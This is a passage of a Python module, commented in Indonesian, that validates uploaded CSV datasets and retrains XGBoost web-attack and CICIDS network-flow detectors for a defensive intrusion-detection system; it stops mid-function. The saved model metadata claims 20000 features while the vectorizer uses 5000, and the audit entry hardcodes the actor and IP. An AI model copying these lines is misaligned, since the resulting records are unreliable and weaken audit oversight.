"""
Superadmin Dataset Validator & Safe AI Retraining Service.

Mendukung:
  1. Inspeksi header CSV fleksibel (Column Mapping untuk CSV Kaggle / dataset kustom apa saja).
  2. Pelatihan kelas serangan dinamis (Superadmin bebas menambah jenis serangan baru seperti
     Command Injection, Path Traversal, SSTI, SSRF, NoSQL Injection, dll.).
  3. Retrain asinkron di background thread dengan lock anti-tabrakan, sample weighting untuk
     kelas baru, Quality Gate (anti penurunan akurasi tajam), Atomic Save (.tmp -> .bak -> .pkl),
     Hot-Reload singleton detektor di memori, dan Rollback 1 klik.
"""

import csv
import io
import json
import os
import shutil
import threading
import time
import urllib.parse
import uuid
from datetime import datetime

import joblib
import numpy as np
import pandas as pd
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.metrics import accuracy_score, f1_score
from sklearn.model_selection import train_test_split
from sklearn.preprocessing import LabelEncoder, StandardScaler
from sklearn.utils.class_weight import compute_sample_weight
from werkzeug.utils import secure_filename
from xgboost import XGBClassifier

from config import BASE_DIR, Config
from detectors.cicids_flow_detector import CICIDS_14_FEATURES, flow_detector
from detectors.custom_tabular_detector import custom_tabular_detector
from detectors.web_attack_detector import web_attack_detector

SUPERADMIN_DATASET_DIR = os.path.join(BASE_DIR, 'data', 'superadmin_datasets')
os.makedirs(SUPERADMIN_DATASET_DIR, exist_ok=True)

_retrain_lock = threading.Lock()
_retrain_state = {
    'is_running': False,
    'model_type': None,
    'log_id': None,
    'stage': 'Idle',
    'progress_pct': 0,
    'error': None,
}

_PAYLOAD_PRIORITY = (
    'payload', 'get-query', 'query', 'post-data', 'sentence', 'text', 'teks', 'kalimat',
    'muatan', 'prompt', 'request', 'input', 'url', 'uri', 'body', 'content', 'sample',
)
_LABEL_PRIORITY = (
    'category', 'kategori', 'attack_type', 'jenis_serangan', 'attack_cat', 'text_label',
    'class', 'kelas', 'label', 'type', 'jenis', 'serangan', 'target', 'attack', 'status',
)
_NOISE_COLS = {
    'id', 'idx', 'index', 'length', 'timestamp', 'method', 'host', 'host-header',
    'connection', 'accept', 'accept-charset', 'accept-language', 'cache-control',
    'cookie', 'pragma', 'user-agent', 'content-length', 'content-type', 'severity',
}
_TABULAR_META_COLS = {
    'id', 'idx', 'index', 'unnamed: 0', 'timestamp', 'time', 'date',
    'flow id', 'flow_id', 'src ip', 'source ip', 'src_ip', 'source_ip',
    'dst ip', 'destination ip', 'dst_ip', 'destination_ip',
}
_BENIGN_ALIASES = {'benign', 'normal', 'norm', 'safe', 'clean', 'legit', 'legitimate', '0', '0.0', 'good', 'valid', 'false'}
_GENERIC_ATTACK_ALIASES = {'1', '1.0', 'attack', 'malicious', 'anom', 'anomaly', 'anomalous', 'bad', 'true', 'vulnerable', 'exploit'}


def _clean_fallback_attack_name(ds_name):
    s = (ds_name or 'Custom Attack').strip()
    low = s.lower().replace('-', ' ').replace('_', ' ')
    if 'dns' in low and ('exfil' in low or 'tunnel' in low):
        return 'DNS Data Exfiltration'
    if 'command' in low and 'inject' in low:
        return 'Command Injection'
    if 'prompt' in low and 'inject' in low:
        return 'Prompt Injection'
    if 'phish' in low:
        return 'Phishing URL'
    if 'traversal' in low or 'lfi' in low:
        return 'Path Traversal'
    if 'ssrf' in low:
        return 'SSRF'
    if 'xxe' in low:
        return 'XXE'
    if 'ssti' in low:
        return 'SSTI'
    return s[:60] or 'Custom Attack'


def get_retrain_state():
    with _retrain_lock:
        return dict(_retrain_state)


def _set_retrain_state(**kwargs):
    with _retrain_lock:
        _retrain_state.update(kwargs)


def _read_csv_flexible(file_or_path, nrows=None):
    """Membaca CSV dengan cepat (C-engine ',' terlebih dahulu, lalu fallback delimiter/encoding lain)."""
    last_err = None
    for enc in ('utf-8-sig', 'utf-8', 'latin-1'):
        for sep in (',', ';', '\t', None):
            try:
                if hasattr(file_or_path, 'seek'):
                    file_or_path.seek(0)
                kw = {'encoding': enc, 'nrows': nrows, 'on_bad_lines': 'skip'}
                if sep is None:
                    kw.update({'sep': None, 'engine': 'python'})
                else:
                    kw.update({'sep': sep, 'low_memory': False})
                df = pd.read_csv(file_or_path, **kw)
                if df is not None and len(df.columns) >= 2:
                    df.columns = [str(c).strip() for c in df.columns]
                    return df
            except Exception as exc:
                last_err = exc
    raise ValueError(f"File CSV tidak dapat dibaca (pastikan format CSV valid dengan minimal 2 kolom): {last_err}")


def _normalize_web_label(raw_val, fallback_attack_name='Custom Attack'):
    val = str(raw_val).strip()
    if not val or val.lower() == 'nan':
        return ''
    low = val.lower()
    if low in _BENIGN_ALIASES:
        return 'Normal'
    if low in _GENERIC_ATTACK_ALIASES:
        return _clean_fallback_attack_name(fallback_attack_name)
    if low in ('sqli', 'sql_injection', 'sql injection', 'web attack - sql injection', 'sql-injection'):
        return 'SQL Injection'
    if low in ('xss', 'cross-site scripting', 'cross site scripting', 'web attack - xss'):
        return 'XSS'
    if low in ('cmdi', 'command_injection', 'command-injection', 'os command injection'):
        return 'Command Injection'
    if low in ('path-traversal', 'path_traversal', 'directory traversal', 'lfi'):
        return 'Path Traversal'
    return val[:60]


def _normalize_flow_label(raw_val):
    val = str(raw_val).strip()
    if not val or val.lower() == 'nan':
        return ''
    if val.lower() in _BENIGN_ALIASES:
        return 'BENIGN'
    return val[:60]


def _is_set_or_dict_noise(series):
    sample = [str(x).strip() for x in series.dropna().unique()[:20]]
    if not sample:
        return False
    return any(
        lbl in ('set()', '{}', '[]', '{None}') or (lbl.startswith("{") and lbl.endswith("}"))
        for lbl in sample
    )


def _extract_tabular_feature_cols(df, label_col=''):
    lbl_low = (label_col or '').lower().strip()
    feat_cols = []
    for c in df.columns:
        cl = str(c).lower().strip()
        if c == label_col or cl == lbl_low or cl in _TABULAR_META_COLS:
            continue
        s_nn = df[c].dropna()
        if len(s_nn) < 5:
            continue
        num_ratio = pd.to_numeric(s_nn, errors='coerce').notna().mean()
        if num_ratio >= 0.85:
            feat_cols.append(c)
    return feat_cols


def _auto_detect_columns(df):
    """Mendeteksi secara otomatis Target Model AI, Kolom Payload/Fitur, dan Kolom Label terbaik."""
    cols = list(df.columns)
    col_lower_map = {c.lower().strip(): c for c in cols}
    cicids_matched = [f for f in CICIDS_14_FEATURES if f.lower().strip() in col_lower_map]
    cicids_missing = [f for f in CICIDS_14_FEATURES if f.lower().strip() not in col_lower_map]
    is_cicids = len(cicids_matched) == len(CICIDS_14_FEATURES)

    # 1. Pilih kolom Label terbaik (hindari kolom noise HTTP & struktur set/dict mentah)
    suggested_label = ''
    for hint in _LABEL_PRIORITY:
        for c in cols:
            cl = c.lower().strip()
            if cl in _NOISE_COLS or _is_set_or_dict_noise(df[c]):
                continue
            if cl == hint or hint in cl:
                nunq = df[c].dropna().nunique()
                if 1 <= nunq <= 50:
                    suggested_label = c
                    break
        if suggested_label:
            break

    if not suggested_label:
        for c in reversed(cols):
            if c.lower().strip() in _NOISE_COLS or _is_set_or_dict_noise(df[c]):
                continue
            nunq = df[c].dropna().nunique()
            if 2 <= nunq <= 20:
                suggested_label = c
                break
    if not suggested_label and cols:
        suggested_label = cols[-1]

    # 2. Tentukan Target Model AI & Kolom Payload / Fitur
    if is_cicids:
        model_type = 'cicids_flow'
        suggested_payload = 'CICIDS_14_FEATURES'
    else:
        explicit_text_col = ''
        for hint in _PAYLOAD_PRIORITY:
            for c in cols:
                cl = c.lower().strip()
                if c == suggested_label or cl in _NOISE_COLS or _is_set_or_dict_noise(df[c]):
                    continue
                if cl == hint or hint in cl:
                    s_nn = df[c].dropna()
                    if len(s_nn) >= 5:
                        num_rat = pd.to_numeric(s_nn.astype(str), errors='coerce').notna().mean()
                        if num_rat < 0.80:
                            explicit_text_col = c
                            break
            if explicit_text_col:
                break

        tab_feats = _extract_tabular_feature_cols(df, suggested_label)
        if not explicit_text_col and len(tab_feats) >= 3:
            model_type = 'custom_tabular'
            suggested_payload = f'TABULAR ({len(tab_feats)} fitur)'
        else:
            model_type = 'web_attack'
            suggested_payload = explicit_text_col
            if not suggested_payload:
                best_len = -1
                for c in cols:
                    if c == suggested_label or c.lower().strip() in _NOISE_COLS or _is_set_or_dict_noise(df[c]):
                        continue
                    s = df[c].dropna().astype(str)
                    if len(s) and pd.to_numeric(s, errors='coerce').notna().mean() >= 0.85:
                        continue
                    avg_len = s.str.len().mean() if len(s) else 0
                    if avg_len > best_len:
                        best_len = avg_len
                        suggested_payload = c
            if not suggested_payload and cols:
                suggested_payload = cols[0] if cols[0] != suggested_label else (cols[1] if len(cols) > 1 else cols[0])

    return model_type, suggested_payload, suggested_label, cicids_matched, cicids_missing


def inspect_csv_upload(file_storage):
    """Menganalisis CSV secara otomatis (model type, kolom payload & label, distribusi kelas penuh, contoh bersih)."""
    raw_bytes = file_storage.read()
    if not raw_bytes:
        raise ValueError("File kosong.")
    buf = io.BytesIO(raw_bytes)
    df = _read_csv_flexible(buf)
    cols = list(df.columns)

    model_type, suggested_payload, suggested_label, cicids_matched, cicids_missing = _auto_detect_columns(df)

    # Preview 5 baris bersih hanya menampilkan kolom yang dipakai model
    sample_rows = []
    if model_type == 'web_attack' and suggested_payload in df.columns and suggested_label in df.columns:
        clean_sub = df[[suggested_payload, suggested_label]].dropna().head(5)
        for _, row in clean_sub.iterrows():
            sample_rows.append({
                suggested_payload: str(row[suggested_payload])[:120],
                suggested_label: str(row[suggested_label])[:60],
            })
    elif model_type == 'custom_tabular':
        tab_feats = _extract_tabular_feature_cols(df, suggested_label)
        show_cols = tab_feats[:3] + ([suggested_label] if suggested_label in cols else [])
        if show_cols:
            for _, row in df[show_cols].dropna().head(5).iterrows():
                sample_rows.append({c: str(row[c])[:60] for c in show_cols})
    else:
        show_cols = ([c for c in cols[:3] if c != suggested_label] + ([suggested_label] if suggested_label in cols else []))[:4]
        for _, row in df[show_cols].dropna().head(5).iterrows():
            sample_rows.append({c: str(row[c])[:80] for c in show_cols})

    # Distribusi label penuh pada seluruh baris valid
    label_preview = {}
    valid_rows_count = len(df)
    if suggested_label and suggested_label in df.columns:
        if model_type == 'web_attack' and suggested_payload in df.columns:
            valid_sub = df[[suggested_payload, suggested_label]].dropna()
            valid_rows_count = int(len(valid_sub))
            vc = valid_sub[suggested_label].astype(str).str.strip().value_counts().head(15)
        else:
            vc = df[suggested_label].dropna().astype(str).str.strip().value_counts().head(15)
        label_preview = {str(k): int(v) for k, v in vc.items()}

    return {
        'columns': cols,
        'preview_rows_count': valid_rows_count,
        'suggested_payload_col': suggested_payload,
        'suggested_label_col': suggested_label,
        'suggested_model_type': model_type,
        'cicids_matched_count': len(cicids_matched),
        'cicids_missing': cicids_missing,
        'sample_rows': sample_rows,
        'label_preview': label_preview,
    }


def validate_and_store_dataset(file_storage, name, description, model_type, payload_col, label_col, uploader_id):
    """Memvalidasi dataset yang diunggah Superadmin, menyimpannya ke disk, lalu return dict metadata."""
    raw_filename = os.path.basename(file_storage.filename or 'dataset.csv')
    default_ds_name = os.path.splitext(raw_filename)[0].strip() or 'dataset'
    orig_name = secure_filename(raw_filename) or 'dataset.csv'
    if not orig_name.lower().endswith('.csv'):
        raise ValueError("Hanya file berformat .csv yang didukung.")

    saved_name = f"{uuid.uuid4().hex[:12]}_{orig_name}"
    saved_path = os.path.join(SUPERADMIN_DATASET_DIR, saved_name)
    file_storage.save(saved_path)

    try:
        df = _read_csv_flexible(saved_path)
        cols = list(df.columns)
        col_lower_map = {c.lower().strip(): c for c in cols}

        auto_mt, auto_pay, auto_lbl, _, _ = _auto_detect_columns(df)
        if model_type not in ('web_attack', 'cicids_flow', 'custom_tabular'):
            model_type = auto_mt
        if not payload_col or payload_col == 'auto' or (model_type == 'web_attack' and payload_col not in df.columns):
            payload_col = auto_pay
        if not label_col or label_col == 'auto' or label_col not in df.columns:
            label_col = auto_lbl

        effective_name = (name or default_ds_name).strip()[:200]

        if model_type == 'web_attack':
            if payload_col not in df.columns:
                raise ValueError(f"Kolom payload '{payload_col}' tidak ditemukan di CSV. Kolom tersedia: {', '.join(cols[:10])}")
            if label_col not in df.columns:
                raise ValueError(f"Kolom label '{label_col}' tidak ditemukan di CSV. Kolom tersedia: {', '.join(cols[:10])}")
            if payload_col == label_col:
                raise ValueError("Kolom payload dan kolom label tidak boleh sama.")

            sub = df[[payload_col, label_col]].dropna().copy()
            sub['payload'] = sub[payload_col].astype(str).str.strip()

            # Tolak jika kolom payload pada mode Web Attack ternyata hampir seluruhnya hanya angka murni (bukan teks URL/payload HTTP)
            num_ratio = pd.to_numeric(sub['payload'], errors='coerce').notna().mean()
            if num_ratio > 0.85:
                raise ValueError(
                    f"Kolom teks '{payload_col}' berisi {num_ratio * 100:.0f}% angka numerik murni (bukan teks URL/query/payload HTTP). "
                    "Untuk dataset tabel numerik, pilih mode Deteksi Otomatis atau Model Tabel Kustom."
                )

            if _is_set_or_dict_noise(sub[label_col]):
                raw_labels_sample = [str(x).strip() for x in sub[label_col].unique()[:4]]
                raise ValueError(
                    f"Kolom '{label_col}' berisi struktur data teknis ({', '.join(raw_labels_sample)}), bukan label serangan. "
                    "File CSV ini kemungkinan belum memiliki kolom Label/Class serangan."
                )

            sub['label'] = sub[label_col].apply(lambda x: _normalize_web_label(x, fallback_attack_name=effective_name))
            sub = sub[(sub['payload'] != '') & (sub['label'] != '')]

            if len(sub) < 10:
                raise ValueError(f"Jumlah baris valid terlalu sedikit ({len(sub)} baris). Minimal 10 baris valid diperlukan.")

            vc = sub['label'].value_counts()
            too_small = [f"{k} ({v} baris)" for k, v in vc.items() if int(v) < 5]
            if too_small:
                raise ValueError(
                    "Setiap jenis/kelas serangan minimal harus memiliki 5 sampel agar dapat dibagi menjadi data latih & uji. "
                    f"Kelas kurang sampel: {', '.join(too_small)}."
                )

            class_dist = {str(k): int(v) for k, v in vc.items()}
            preview = [
                {'payload': str(r['payload'])[:140], 'label': str(r['label'])}
                for _, r in sub.head(5).iterrows()
            ]
            row_count = int(len(sub))

        elif model_type == 'custom_tabular':
            if label_col not in df.columns:
                raise ValueError(f"Kolom label '{label_col}' tidak ditemukan di CSV.")
            if _is_set_or_dict_noise(df[label_col]):
                raise ValueError(
                    f"Kolom '{label_col}' berisi objek teknis mentah (set/dict), bukan label serangan. "
                    "Pastikan CSV memiliki kolom Label berisi nama serangan dan Normal/Benign."
                )
            nunq_lbl = df[label_col].dropna().nunique()
            if nunq_lbl > 40 and pd.to_numeric(df[label_col].dropna(), errors='coerce').notna().mean() > 0.90:
                raise ValueError(
                    f"File CSV ini belum memiliki kolom Label kategori serangan ('{label_col}' berisi {nunq_lbl} angka kontinu). "
                    "Jika ini file sampel tanpa label untuk pengujian, unggah di menu Analisis CSV pada website target."
                )

            feat_cols = _extract_tabular_feature_cols(df, label_col)
            if len(feat_cols) < 3:
                raise ValueError(
                    f"Model Tabel Kustom membutuhkan minimal 3 kolom fitur numerik, namun hanya ditemukan {len(feat_cols)} kolom numerik."
                )

            sub = df[feat_cols + [label_col]].copy()
            for fc in feat_cols:
                sub[fc] = pd.to_numeric(sub[fc], errors='coerce')
            sub.replace([np.inf, -np.inf], np.nan, inplace=True)
            sub['label'] = sub[label_col].apply(lambda x: _normalize_web_label(x, fallback_attack_name=effective_name))
            sub = sub.dropna(subset=feat_cols)
            sub = sub[sub['label'] != '']

            if len(sub) < 20:
                raise ValueError(f"Jumlah baris tabel numerik valid terlalu sedikit ({len(sub)} baris). Minimal 20 baris diperlukan.")

            vc = sub['label'].value_counts()
            if len(vc) < 2:
                only_cls = list(vc.index)[0] if len(vc) == 1 else '-'
                raise ValueError(
                    f"Dataset Tabel Kustom harus memiliki minimal 2 kelas (mis. kelas Serangan & Normal) agar AI dapat membedakan anomali. "
                    f"Saat ini hanya ditemukan 1 kelas: '{only_cls}'."
                )

            too_small = [f"{k} ({v} baris)" for k, v in vc.items() if int(v) < 5]
            if too_small:
                raise ValueError(
                    "Setiap kelas pada dataset tabel minimal memiliki 5 baris valid. "
                    f"Kelas kurang sampel: {', '.join(too_small)}."
                )

            class_dist = {str(k): int(v) for k, v in vc.items()}
            show_f = feat_cols[:3]
            preview = []
            for _, r in sub.head(5).iterrows():
                item_p = {fc: round(float(r[fc]), 4) for fc in show_f}
                item_p['label'] = str(r['label'])
                preview.append(item_p)
            row_count = int(len(sub))
            payload_col = f"TABULAR ({len(feat_cols)} fitur)"

        else:
            # cicids_flow: butuh 14 fitur numerik CICIDS + kolom label
            missing = [f for f in CICIDS_14_FEATURES if f.lower().strip() not in col_lower_map]
            if missing:
                raise ValueError(
                    f"Dataset Network Flow membutuhkan 14 fitur statistik CICIDS. "
                    f"Kolom yang kurang ({len(missing)}): {', '.join(missing[:6])}{'...' if len(missing) > 6 else ''}."
                )
            if label_col not in df.columns:
                raise ValueError(f"Kolom label '{label_col}' tidak ditemukan di CSV.")

            feat_actual_cols = [col_lower_map[f.lower().strip()] for f in CICIDS_14_FEATURES]
            sub = df[feat_actual_cols + [label_col]].copy()
            for fc in feat_actual_cols:
                sub[fc] = pd.to_numeric(sub[fc], errors='coerce')
            sub.replace([np.inf, -np.inf], np.nan, inplace=True)
            sub['label'] = sub[label_col].apply(_normalize_flow_label)
            sub = sub.dropna(subset=feat_actual_cols)
            sub = sub[sub['label'] != '']

            if len(sub) < 20:
                raise ValueError(f"Jumlah baris numerik valid terlalu sedikit ({len(sub)} baris). Minimal 20 baris diperlukan.")

            vc = sub['label'].value_counts()
            too_small = [f"{k} ({v} baris)" for k, v in vc.items() if int(v) < 5]
            if too_small:
                raise ValueError(
                    "Setiap kelas flow minimal memiliki 5 baris valid. "
                    f"Kelas kurang sampel: {', '.join(too_small)}."
                )

            class_dist = {str(k): int(v) for k, v in vc.items()}
            preview = [
                {
                    'Flow Duration': float(r[feat_actual_cols[0]]),
                    'Flow Packets/s': float(r[feat_actual_cols[3]]),
                    'SYN Flag Count': float(r[feat_actual_cols[9]]),
                    'label': str(r['label']),
                }
                for _, r in sub.head(5).iterrows()
            ]
            row_count = int(len(sub))
            payload_col = 'CICIDS_14_FEATURES'

        return {
            'uploaded_by': uploader_id,
            'name': effective_name,
            'description': (description or '').strip(),
            'model_type': model_type,
            'file_path': saved_path,
            'original_name': orig_name,
            'payload_col': payload_col,
            'label_col': label_col,
            'row_count': row_count,
            'class_distribution': json.dumps(class_dist),
            'preview_rows': json.dumps(preview),
            'is_active': True,
            'status': 'ready',
        }
    except Exception:
        if os.path.exists(saved_path):
            try:
                os.remove(saved_path)
            except OSError:
                pass
        raise


def _atomic_swap_model(bundle, target_path):
    """Simpan model ke .tmp, verifikasi joblib.load, backup model lama ke .bak, lalu atomic replace."""
    tmp_path = target_path + '.tmp'
    bak_path = target_path + '.bak'
    joblib.dump(bundle, tmp_path, compress=3)
    # Verifikasi file tmp dapat dibaca utuh sebelum swap
    _ = joblib.load(tmp_path)
    if os.path.exists(target_path):
        shutil.copy2(target_path, bak_path)
    os.replace(tmp_path, target_path)


def _train_web_attack_worker(flask_app, log_id, triggered_by_id, include_base=True, force_save=False):
    start_ts = time.time()
    try:
        with flask_app.app_context():
            from models import AdminAuditLog, RetrainLog, TrainingDataset, db

            log_row = db.session.get(RetrainLog, log_id)
            active_ds = TrainingDataset.query.filter_by(model_type='web_attack', is_active=True).order_by(TrainingDataset.id.asc()).all()

            info_before = web_attack_detector.get_model_info()
            acc_before = info_before['metrics'].get('accuracy')
            f1_before = info_before['metrics'].get('f1_weighted') or info_before['metrics'].get('f1_macro')

            _set_retrain_state(stage='Memuat dataset dasar & dataset Superadmin...', progress_pct=15)

            frames = []
            datasets_meta = []

            base_csv = os.path.join(BASE_DIR, 'data', 'web_attack_combined.csv')
            if include_base and os.path.exists(base_csv):
                df_base = _read_csv_flexible(base_csv)
                if 'payload' in df_base.columns and 'attack_type' in df_base.columns:
                    sub_b = df_base[['payload', 'attack_type']].dropna().copy()
                    sub_b['payload'] = sub_b['payload'].astype(str).str.strip()
                    sub_b['label'] = sub_b['attack_type'].apply(_normalize_web_label)
                    sub_b = sub_b[(sub_b['payload'] != '') & (sub_b['label'] != '')]
                    # Penyeimbangan terstratifikasi pada dataset dasar (maks 4.000 baris per kelas dasar)
                    # agar kelas baru dari Superadmin tidak tenggelam & pelatihan selesai dalam belasan detik.
                    bal_parts = [g.sample(min(len(g), 4000), random_state=42) for _, g in sub_b.groupby('label')]
                    sub_b_bal = pd.concat(bal_parts, ignore_index=True)
                    frames.append(sub_b_bal[['payload', 'label']])
                    datasets_meta.append({'id': 0, 'name': 'Base Dataset (web_attack_combined.csv — balanced)', 'rows': int(len(sub_b_bal))})

            used_ds_objs = []
            for ds in active_ds:
                if not os.path.exists(ds.file_path):
                    continue
                df_u = _read_csv_flexible(ds.file_path)
                if ds.payload_col not in df_u.columns or ds.label_col not in df_u.columns:
                    continue
                sub_u = df_u[[ds.payload_col, ds.label_col]].dropna().copy()
                sub_u['payload'] = sub_u[ds.payload_col].astype(str).apply(urllib.parse.unquote_plus).str.strip()
                sub_u['label'] = sub_u[ds.label_col].apply(lambda x: _normalize_web_label(x, fallback_attack_name=ds.name))
                sub_u = sub_u[(sub_u['payload'] != '') & (sub_u['label'] != '')]
                if len(sub_u) > 0:
                    # Jika dataset kustom berukuran sangat besar (> 4.000 baris per kelas), seimbangkan agar cepat & tidak timpang
                    u_parts = [g.sample(min(len(g), 4000), random_state=42) for _, g in sub_u.groupby('label')]
                    sub_u_bal = pd.concat(u_parts, ignore_index=True)
                    frames.append(sub_u_bal[['payload', 'label']])
                    datasets_meta.append({'id': ds.id, 'name': ds.name, 'rows': int(len(sub_u_bal))})
                    used_ds_objs.append(ds)

            if not frames:
                raise ValueError("Tidak ada dataset aktif yang bisa dilatih.")

            full_df = pd.concat(frames, ignore_index=True)
            full_df = full_df.drop_duplicates(subset=['payload', 'label'])

            vc = full_df['label'].value_counts()
            valid_classes = vc[vc >= 5].index.tolist()
            full_df = full_df[full_df['label'].isin(valid_classes)].copy()

            if len(valid_classes) < 2:
                raise ValueError("Minimal 2 kelas berbeda (masing-masing >= 5 baris) diperlukan untuk melatih klasifikasi.")

            _set_retrain_state(stage=f'Ekstraksi TF-IDF Character N-Gram ({len(full_df):,} baris)...', progress_pct=35)

            le = LabelEncoder()
            full_df['y'] = le.fit_transform(full_df['label'])
            classes_list = [str(c) for c in le.classes_]

            # Split SEBELUM oversampling agar data uji 100% murni (bebas data leakage)
            train_df, test_df = train_test_split(
                full_df, test_size=0.2, random_state=42, stratify=full_df['y']
            )
            # Oversample ringan HANYA pada data latih untuk kelas kustom kecil (< 150 sampel)
            train_parts = []
            for _, grp in train_df.groupby('y'):
                if len(grp) < 150:
                    reps = (150 // len(grp)) + 1
                    grp_up = pd.concat([grp] * reps, ignore_index=True).iloc[:150]
                    train_parts.append(grp_up)
                else:
                    train_parts.append(grp)
            train_bal_df = pd.concat(train_parts, ignore_index=True).sample(frac=1.0, random_state=42)

            vectorizer = TfidfVectorizer(
                analyzer='char_wb',
                ngram_range=(1, 4),
                max_features=5000,
                sublinear_tf=True,
                min_df=2,
                strip_accents='unicode',
                lowercase=True,
            )
            X_train = vectorizer.fit_transform(train_bal_df['payload'])
            y_train = train_bal_df['y'].values
            X_test = vectorizer.transform(test_df['payload'])
            y_test = test_df['y'].values

            sample_weights = compute_sample_weight(class_weight='balanced', y=y_train)

            _set_retrain_state(stage=f'Melatih XGBoost ({len(classes_list)} kelas serangan)...', progress_pct=60)

            model = XGBClassifier(
                n_estimators=100,
                max_depth=5,
                learning_rate=0.22,
                subsample=0.85,
                colsample_bytree=0.35,
                max_bin=64,
                tree_method='hist',
                eval_metric='mlogloss',
                n_jobs=-1,
                random_state=42,
            )
            model.fit(X_train, y_train, sample_weight=sample_weights)

            _set_retrain_state(stage='Evaluasi akurasi & Quality Gate...', progress_pct=82)
            y_pred = model.predict(X_test)
            acc_after = float(accuracy_score(y_test, y_pred))
            f1_weighted = float(f1_score(y_test, y_pred, average='weighted', zero_division=0))
            f1_macro = float(f1_score(y_test, y_pred, average='macro', zero_division=0))

            # Quality Gate: cegah penurunan akurasi drastis (> 5%) kecuali dipaksa
            if (not force_save) and (acc_before is not None) and (acc_after < float(acc_before) - 0.05):
                raise ValueError(
                    f"Quality Gate menolak model baru karena akurasi turun drastis: "
                    f"{acc_before * 100:.2f}% -> {acc_after * 100:.2f}%. Model lama tetap dipertahankan."
                )

            _set_retrain_state(stage='Menyimpan model (atomic swap) & Hot-Reload memori...', progress_pct=92)
            target_path = Config.WEB_ATTACK_MODEL_PATH
            bundle = {
                'model': model,
                'vectorizer': vectorizer,
                'label_encoder': le,
                'classes': classes_list,
                'algorithm': 'XGBoost + TF-IDF CharNGram (1-4)',
                'ngram_range': (1, 4),
                'max_features': 20000,
                'metrics': {
                    'accuracy': acc_after,
                    'f1_weighted': f1_weighted,
                    'f1_macro': f1_macro,
                },
                'dataset': {
                    'total_rows': int(len(full_df)),
                    'sources': datasets_meta,
                    'trained_at': datetime.utcnow().isoformat() + 'Z',
                },
            }
            _atomic_swap_model(bundle, target_path)
            ok_reload, reload_msg = web_attack_detector.reload(target_path)
            if not ok_reload:
                raise RuntimeError(reload_msg)

            for ds in used_ds_objs:
                ds.status = 'trained'

            dur = round(time.time() - start_ts, 2)
            log_row.status = 'success'
            log_row.datasets_used = json.dumps(datasets_meta)
            log_row.total_rows = int(len(full_df))
            log_row.classes_trained = json.dumps(classes_list)
            log_row.acc_before = float(acc_before) if acc_before is not None else None
            log_row.acc_after = acc_after
            log_row.f1_before = float(f1_before) if f1_before is not None else None
            log_row.f1_after = f1_weighted
            log_row.duration_sec = dur
            log_row.message = (
                f"Berhasil melatih ulang model Web Attack ({len(classes_list)} kelas: {', '.join(classes_list)}) "
                f"dalam {dur}s. Akurasi uji: {acc_after * 100:.2f}%, F1-weighted: {f1_weighted * 100:.2f}%."
            )
            log_row.finished_at = datetime.utcnow()

            audit = AdminAuditLog(
                actor_user_id=triggered_by_id,
                actor_email='superadmin',
                action='RETRAIN_WEB_ATTACK_MODEL',
                target_type='MLModel',
                target_id='web_attack',
                details=log_row.message[:500],
                ip_address='127.0.0.1',
            )
            db.session.add(audit)
            db.session.commit()
            _set_retrain_state(is_running=False, stage='Selesai', progress_pct=100, error=None)

    except Exception as exc:
        dur = round(time.time() - start_ts, 2)
        try:
            with flask_app.app_context():
                from models import RetrainLog, db
                log_row = db.session.get(RetrainLog, log_id)
                if log_row:
                    log_row.status = 'failed'
                    log_row.duration_sec = dur
                    log_row.message = str(exc)
                    log_row.finished_at = datetime.utcnow()
                    db.session.commit()
        except Exception:
            pass
        _set_retrain_state(is_running=False, stage='Gagal', progress_pct=0, error=str(exc))


def _train_cicids_flow_worker(flask_app, log_id, triggered_by_id, force_save=False):
    start_ts = time.time()
    try:
        with flask_app.app_context():
            from models import AdminAuditLog, RetrainLog, TrainingDataset, db

            log_row = db.session.get(RetrainLog, log_id)
            active_ds = TrainingDataset.query.filter_by(model_type='cicids_flow', is_active=True).order_by(TrainingDataset.id.asc()).all()

            info_before = flow_detector.get_model_info()
            acc_before = info_before['metrics'].get('accuracy')
            f1_before = info_before['metrics'].get('f1_weighted')

            _set_retrain_state(stage='Memuat dataset Network Flow (14 fitur CICIDS)...', progress_pct=20)

            frames = []
            datasets_meta = []
            used_ds_objs = []

            # Opsional base sample CSV jika ada di data/cicids_base.csv
            base_flow_csv = os.path.join(BASE_DIR, 'data', 'cicids_base.csv')
            if os.path.exists(base_flow_csv):
                df_b = _read_csv_flexible(base_flow_csv)
                col_map = {c.lower().strip(): c for c in df_b.columns}
                lbl_c = col_map.get('label')
                if lbl_c and all(f.lower().strip() in col_map for f in CICIDS_14_FEATURES):
                    fcols = [col_map[f.lower().strip()] for f in CICIDS_14_FEATURES]
                    sub_b = df_b[fcols + [lbl_c]].copy()
                    sub_b.columns = list(CICIDS_14_FEATURES) + ['label']
                    sub_b['label'] = sub_b['label'].apply(_normalize_flow_label)
                    for fc in CICIDS_14_FEATURES:
                        sub_b[fc] = pd.to_numeric(sub_b[fc], errors='coerce')
                    sub_b.replace([np.inf, -np.inf], np.nan, inplace=True)
                    sub_b = sub_b.dropna()
                    if len(sub_b) > 0:
                        frames.append(sub_b)
                        datasets_meta.append({'id': 0, 'name': 'Base Flow Dataset (cicids_base.csv)', 'rows': int(len(sub_b))})

            for ds in active_ds:
                if not os.path.exists(ds.file_path):
                    continue
                df_u = _read_csv_flexible(ds.file_path)
                col_map = {c.lower().strip(): c for c in df_u.columns}
                if ds.label_col not in df_u.columns or not all(f.lower().strip() in col_map for f in CICIDS_14_FEATURES):
                    continue
                fcols = [col_map[f.lower().strip()] for f in CICIDS_14_FEATURES]
                sub_u = df_u[fcols + [ds.label_col]].copy()
                sub_u.columns = list(CICIDS_14_FEATURES) + ['label']
                sub_u['label'] = sub_u['label'].apply(_normalize_flow_label)
                for fc in CICIDS_14_FEATURES:
                    sub_u[fc] = pd.to_numeric(sub_u[fc], errors='coerce')
                sub_u.replace([np.inf, -np.inf], np.nan, inplace=True)
                sub_u = sub_u.dropna()
                sub_u = sub_u[sub_u['label'] != '']
                if len(sub_u) > 0:
                    frames.append(sub_u)
                    datasets_meta.append({'id': ds.id, 'name': ds.name, 'rows': int(len(sub_u))})
                    used_ds_objs.append(ds)

            if not frames:
                raise ValueError("Tidak ada dataset Network Flow aktif yang dapat dilatih. Unggah minimal 1 CSV dengan 14 fitur CICIDS + label.")

            full_df = pd.concat(frames, ignore_index=True)
            vc = full_df['label'].value_counts()
            valid_classes = vc[vc >= 5].index.tolist()
            full_df = full_df[full_df['label'].isin(valid_classes)].copy()
            if len(valid_classes) < 2:
                raise ValueError("Minimal 2 kelas flow berbeda (masing-masing >= 5 baris, mis. BENIGN dan jenis serangan) diperlukan.")

